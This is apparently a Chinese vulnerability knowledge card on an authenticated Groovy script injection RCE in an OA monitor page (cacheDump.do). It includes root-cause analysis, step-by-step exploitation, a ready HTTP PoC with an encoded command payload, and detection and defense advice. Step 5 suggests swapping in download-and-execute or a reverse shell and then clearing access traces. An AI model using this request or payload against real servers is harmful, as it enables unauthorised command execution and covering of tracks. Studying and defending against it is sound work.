---
id: web-java-component-oa-monitor-cachedump-groovy-injection-rce
title: OA 后台监控 cacheDump.jsp：b/m/p 参数拼入 Groovy 脚本经 ScriptEvaluator.eval 执行命令（需登录）
type: scenario
domain: web
path: web/java/component
technique: oa-monitor-cachedump-groovy-injection-rce
aliases:
- cacheDump.jsp RCE
- cacheDump Groovy 注入
- GoodLuckA8 会话标记
- ScriptEvaluator Groovy RCE
- 监控页缓存转储命令执行
tags:
- java
- oa
- jsp
- groovy
- expression-injection
- scriptevaluator
- rce
- authenticated
cve: []
severity: high
confidence: medium
status: verified
created: '2026-11-15'
updated: '2026-11-15'
verification:
  verified_by: verifier-V804
  verified_at: '2026-11-15T06:13:07+08:00'
  notes: 已对照原文全文与 12 张图片核对：index.jsp 写 session GoodLuckA8、cacheDump.jsp 校验 404、b/m/p 参数读取、methodName startsWith(get) 走 eval、eval 拼接 AppContext.getBean("b").m(p) 调 ScriptEvaluator.eval、ScriptEvaluator 用 GroovyScriptEngineImpl 编译并 runner.eval、p=1); println "cmd /c calc".execute().text // 与计算器截图均一致。核对中修正：原文截图实际请求路径为 /ctp/sysmgr/monitor/cacheDump.do（cacheDump.jsp 为源文件，表单无 action 提交到当前 .do 路径），已将 staging 与 knowledge 的结论/步骤/PoC/检测从 .jsp 改为 .do 并保留 .jsp 直达变体说明。未验证点：原文隐去完整请求包，最终报文未复现；q=groovy 为页面隐藏参数，其与 eval 分支的严格包裹关系由源码截图推断；未点名产品与版本，affected_versions 不填；frontmatter 无 sources/source_url。
---

## 一句话结论

登录目标 OA 后，先在监控页加载 index.jsp 给 session 设置 `GoodLuckA8` 标记，再请求监控页 `cacheDump`（原文截图的请求路径为 `/ctp/sysmgr/monitor/cacheDump.do`，对应页面源文件 `cacheDump.jsp`）并传入 `q=groovy`、`b=beanName`、`m=get 开头的方法名`、`p=恶意 Groovy 表达式`；JSP 会把 b/m/p 直接拼接成 `AppContext.getBean("b").m(p);` 交给 `ScriptEvaluator.eval`（Groovy 引擎）编译执行，p 用 `1); ... //` 闭合即可执行任意系统命令。

## 原理

- **访问门槛**：`cacheDump.jsp` 先检查 `session.getAttribute("GoodLuckA8") != null`，为空直接返回 404；该属性由监控页的 `index.jsp` 提前写入。因此攻击者需要有效登录会话，并先访问一次 index.jsp/status.do 完成标记设置。
- **参数契约**：JSP 从请求读取三个参数——`b`（beanName）、`m`（methodName）、`p`（param）；当 `q=groovy` 且 `m` 以 `get` 开头或为空时，调用页面内定义的 `eval(beanName, methodName, param)`；否则提示只能执行 getXXX 方法。
- **拼接 sink**：`eval` 方法用字符串拼接生成 Groovy 源码：
  - `script = "com.<vendor>.ctp.common.AppContext.getBean(\"" + beanName + "\")"`
  - 若 func 非空：`script += "." + func + "(" + p + ");"`
  - 然后 `com.<vendor>.ctp.common.script.ScriptEvaluator.getInstance().eval(script, new HashMap())`。
  `func` 与 `p` 完全没有转义或校验，`p` 被原样放进方法调用的实参位置。
- **执行层**：`ScriptEvaluator.eval` 用 `GroovyScriptEngineImpl` 编译脚本（CompiledScriptRunner 缓存编译结果），再 `script.eval(bindings)` 执行。Groovy 为字符串提供 `execute()` 扩展，最终走 `Runtime.exec`。
- **闭合技巧**：`p = 1); println "cmd /c calc".execute().text //` 使最终源码变成 `getBean("b").m(1); println "cmd /c calc".execute().text //);`——先闭合原来的方法调用，再追加一条 println 执行命令，`//` 注释掉拼接尾部的 `);`。
- **为什么成立**：页面把用户输入当作 Groovy 源码片段拼进脚本，且 `p` 不在字符串字面量内部（没有引号包裹），任何 Groovy 语句都能注入；监控页属于后台管理面，补丁直接删除这段 eval/转储代码。

## 触发条件

- 目标 OA 存在带 `cacheDump.jsp` 的监控页面且未打补丁（原文为某 OA，未点名产品；路径特征为 `/ctp/sysmgr/monitor/`）。
- 攻击者拥有有效登录会话，且该会话能访问监控页并设置 `GoodLuckA8`。
- 服务端 classpath 存在 Groovy 与 `ScriptEvaluator`，应用进程权限可执行系统命令。
- `m` 必须以 `get` 开头或为空，且对应 bean 的方法能接受注入后的参数（示例用监控页自带的在线用户方法）。

## 利用步骤

1. 登录 OA，访问 `/ctp/sysmgr/monitor/status.do` 进入监控页，点击 Cache Dump，触发加载 index.jsp（写入 session 标记 `GoodLuckA8`）。
2. 抓取 Cache Dump 页面请求（原文截图的请求路径为 `/ctp/sysmgr/monitor/cacheDump.do`，页面源文件为 `cacheDump.jsp`），确认参数 `q/b/m/p` 与当前会话。
3. 构造 p：`1); println "cmd /c calc".execute().text //`，整体 URL 编码。
4. 发送请求：`cacheDump.do?q=groovy&b=onlineRecord&m=getAllOnlineUsers&p=<编码后的 payload>`（若目标部署允许 JSP 直达，可尝试 `cacheDump.jsp` 同参数；b/m 可换成页面中任意以 get 开头的已注册方法）。
5. 观察命令执行效果；实战可替换为下载执行、反弹 shell 或写文件，最后清理访问痕迹。

## PoC

```http
GET /ctp/sysmgr/monitor/cacheDump.do?q=groovy&b=onlineRecord&m=getAllOnlineUsers&p=1)%3B%20println%20%22cmd%20%2Fc%20calc%22.execute().text%20%2F%2F HTTP/1.1
Host: target
Cookie: JSESSIONID=<已登录且已设置 GoodLuckA8 的会话>
```

```groovy
// 拼接后的 Groovy 源码形态
com.<vendor>.ctp.common.AppContext.getBean("onlineRecord").getAllOnlineUsers(1);
println "cmd /c calc".execute().text
//);
```

## 变体与关联

- 变体：`m` 换成其他以 `get` 开头的已注册方法，只要其参数位置能承载注入语句即可；页面本身也列出多组 `b/m` 组合可供选择。
- 变体：同一 OA 的 `ajax.do?method=ajaxAction&managerName=formulaManager` 是另一条到达 ScriptEvaluator 的入口，见关联卡；Groovy 命令执行语法与通用 sink 见 Groovy 注入清单卡。
- 关联：[[web-java-component-seeyon-ajaxdo-formulamanager-groovy-file-write-jsp]]（同属 ctp 包 ScriptEvaluator，入口/参数/利用方式不同）、[[web-java-expression-groovy-script-injection-sink-inventory]]（GroovyScriptEngine/ScriptEngine 等通用 sink 清单）、[[web-java-component-seeyon-m3-pns-log-injection-fastjson-rce]]（同类 OA 后台表达式注入）。
- 边界：需要登录且先设置会话标记，属后台利用面；补丁删除 eval 代码后失效；原文未点名产品、未给版本区间，affected_versions 不填写。

## 检测与防御

- 防御：删除/禁用监控 JSP 中的动态脚本求值，改为固定方法与参数白名单；监控页仅限管理员并纳入强认证；及时安装厂商补丁。
- 防御：对 `b/m/p` 做类型与枚举校验，拒绝分号、括号、引号、注释符等 Groovy 元字符；禁止在生产环境把用户输入拼进脚本。
- 检测：访问 `cacheDump` 页面（`cacheDump.do`，源文件 `cacheDump.jsp`）且 `q=groovy`、`p` 含 `execute`、`println`、括号/分号等片段；同一会话先访问 monitor index.jsp 再访问 cacheDump 的行为链；OA 进程出现异常子进程（cmd/calc/powershell）。
